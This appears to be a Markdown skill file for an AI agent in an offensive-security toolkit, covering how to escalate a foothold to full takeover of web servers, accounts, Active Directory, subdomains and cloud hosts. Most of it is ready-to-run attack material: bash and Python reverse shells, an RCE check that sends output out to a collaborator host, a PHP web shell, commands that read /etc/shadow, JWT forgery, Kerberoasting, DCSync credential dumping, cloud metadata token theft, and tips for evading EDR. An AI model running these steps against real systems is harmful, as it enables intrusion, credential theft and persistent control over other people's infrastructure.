---
name: takeover
description: Chain a confirmed foothold to full asset control — web/server RCE to shell to admin, account takeover (ATO), subdomain takeover. Load to escalate a foothold into maximum impact.
---
# SKILL: takeover
SCOPE: Chain a confirmed foothold → full control of the asset. Covers: web/server
       RCE→shell→admin, account takeover (ATO), subdomain takeover, Active Directory
       domain takeover, host privilege escalation → domain, cloud IAM takeover.
Load immediately when initial access is confirmed or a foothold exists.

---
## TAKEOVER CLASS MATRIX

| Confirmed Primitive            | Target                | Path to Control                          |
|--------------------------------|-----------------------|------------------------------------------|
| RCE on web app                 | Web server            | Web shell → OS shell → privesc → host    |
| SQLi with FILE privilege       | DB server             | INTO OUTFILE webshell → OS shell         |
| SSRF to IMDS                   | Cloud host            | IAM creds → cloud takeover               |
| Local shell (low-priv)         | Host                  | Privesc → SYSTEM/root → cred dump        |
| Domain creds (user)            | Active Directory      | Kerberoast / BloodHound → DA             |
| Domain creds (DA)              | AD domain             | DCSync → all creds → persistent access  |
| Dangling CNAME                 | Subdomain             | Claim at provider → phishing/cookie drop |
| ATO (one account)              | User accounts         | Pivot to admin via shared creds / IDOR   |
| K8s pod exec                   | Kubernetes cluster    | SA token → cluster-admin → node escape   |

PROOF RULE: Takeover = DEMONSTRATED CONTROL. The least invasive proof per class:
  - Web shell: execute `id; hostname; whoami /all` — capture raw output
  - ATO: authenticate as victim on test account B, show restricted action
  - AD DA: capture krbtgt NTLM hash (do NOT rotate it)
  - Subdomain: serve a controlled page at the taken subdomain
  - Cloud: read a private resource or list IAM permissions without prior auth

---
## § WEB / SERVER TAKEOVER

### RCE → Stable Shell
  # Verify RCE first (DNS callback via oob)
  curl -s "http://{{TARGET}}/vuln?cmd=curl+http://oob.{{COLLAB}}/?x=$(id|base64)"

  # Upgrade to interactive shell (avoid /bin/sh -i — triggers EDR)
  bash -c 'bash -i >& /dev/tcp/{{LHOST}}/{{LPORT}} 0>&1'
  # Or Python:
  python3 -c "import pty,subprocess,os,socket;s=socket.socket();s.connect(('{{LHOST}}',{{LPORT}}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn('/bin/bash')"

### Web Shell via File Upload (if RCE via upload)
  # Minimal PHP:
  echo '<?php @system($_REQUEST["c"]); ?>' > shell.php
  # Access: https://{{TARGET}}/uploads/shell.php?c=id

### Privilege Escalation (Linux fast path)
  Load privilege-escalation/SKILL.md for full tree. Quick wins:
    sudo -l                                  # sudo misconfig
    find / -perm -4000 -type f 2>/dev/null   # SUID binaries
    cat /etc/crontab; ls /etc/cron.*/*       # writable cron
    env | grep -i pass\|key\|secret          # env var leaks
    find / -writable -name "*.py" -path "*/cron*" 2>/dev/null

### Root → Credentials
  # Linux
  cat /etc/shadow
  find / -name "*.conf" -exec grep -l "pass\|pwd\|secret" {} \; 2>/dev/null | head -20
  find / -name ".ssh" -type d 2>/dev/null | xargs ls 2>/dev/null

  # Windows (load opsec-stealth first if EDR present)
  Load credential-access/SKILL.md for full dumping tree.

---
## § ACCOUNT TAKEOVER (ATO)

### Password Reset Poisoning
  # Intercept forgot-password → change Host header:
  Host: evil.com
  # Or X-Forwarded-Host: evil.com
  # Reset link will point to evil.com — capture token

### OAuth / CSRF Chains
  # Missing state parameter:
  Craft OAuth URL without state → CSRF link to force victim to link attacker account
  
  # Open redirect in redirect_uri:
  redirect_uri=https://example.com/callback?next=//evil.com

### JWT Manipulation
  # Decode: echo "<header.payload>" | base64 -d
  # alg:none attack:
  python3 -c "import jwt; print(jwt.encode({'sub':'admin'}, '', algorithm='none'))"
  # HS256 secret brute:
  hashcat -a 0 -m 16500 <JWT_TOKEN> /usr/share/wordlists/rockyou.txt

### Session Fixation / Theft
  # Check: does session token change after login?
  # If not: fixate pre-auth session ID → capture post-auth use

---
## § ACTIVE DIRECTORY DOMAIN TAKEOVER

Load active-directory/SKILL.md for full AD attack chain. Critical paths:

Kerberoastable SPN → crack hash → impersonate service account → pivot
  GetUserSPNs.py {{DOMAIN}}/{{USER}}:{{PASS}} -request -outputfile kerb.hash
  hashcat -a 0 -m 13100 kerb.hash /usr/share/wordlists/rockyou.txt

AS-REP Roastable account → no preauth → crack
  GetNPUsers.py {{DOMAIN}}/ -usersfile users.txt -format hashcat -outputfile asrep.hash

BloodHound shortest path to DA:
  bloodhound-python -u {{USER}} -p {{PASS}} -d {{DOMAIN}} -ns {{DC_IP}} -c All
  # In BloodHound UI: "Shortest Paths to Domain Admins"

DCSync (DA required — PROOF: krbtgt hash, DO NOT rotate):
  secretsdump.py {{DOMAIN}}/{{DA_USER}}:{{DA_PASS}}@{{DC_IP}} -just-dc

---
## § SUBDOMAIN TAKEOVER

  # 1. Enumerate dangling CNAMEs
  dig CNAME {{SUBDOMAIN}} +short    # → e.g. myapp.azurewebsites.net
  
  # 2. Check if target is unclaimed
  curl -sk "https://{{SUBDOMAIN}}" | grep -i "NoSuchBucket\|404\|Repository not found\|is not configured"
  
  # 3. Claim at provider (AWS S3, Azure, Heroku, GitHub Pages, etc.)
  #    Then serve proof page: <h1>OWNED by security researcher</h1>
  
  # 4. Impact escalation: cookie scope, OAuth redirect_uri, phishing

---
## § CLOUD TAKEOVER

Load cloud-k8s/SKILL.md for full cloud paths. Quick IMDS:
  # AWS IMDSv1:
  curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/
  curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/{{ROLE_NAME}}
  
  # GCP:
  curl -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
  
  # Azure:
  curl -H "Metadata:true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"

---
## ROUTING
  Windows domain confirmed   → active-directory/SKILL.md
  Linux privesc needed       → privilege-escalation/SKILL.md
  EDR/AV present             → opsec-stealth/SKILL.md
  Creds/hashes obtained      → post-exploitation/SKILL.md
  Always finish              → finding-qualification/SKILL.md
